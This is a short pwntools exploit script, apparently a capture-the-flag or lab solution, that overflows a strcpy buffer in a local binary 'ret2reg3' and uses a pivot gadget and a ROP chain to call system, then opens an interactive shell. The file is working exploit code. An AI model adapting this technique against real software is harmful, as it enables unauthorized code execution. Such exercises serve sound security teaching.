#!/usr/bin/env python3
from pwn import *

elf = ELF('./ret2reg3', checksec=False)
p = process(elf.path)

offset = 0x4c + 4
pivot_gadget = 0x080491e6
system = 0x080490b0
cmd_addr = 0x0804c008

rop = flat([
    system,
    0xdeadbeef,
    cmd_addr,
])

payload = rop.ljust(offset, b'A') + p32(pivot_gadget)
assert b'\x00' not in payload, 'strcpy cannot contain NUL bytes'

p.sendline(payload)
p.interactive()
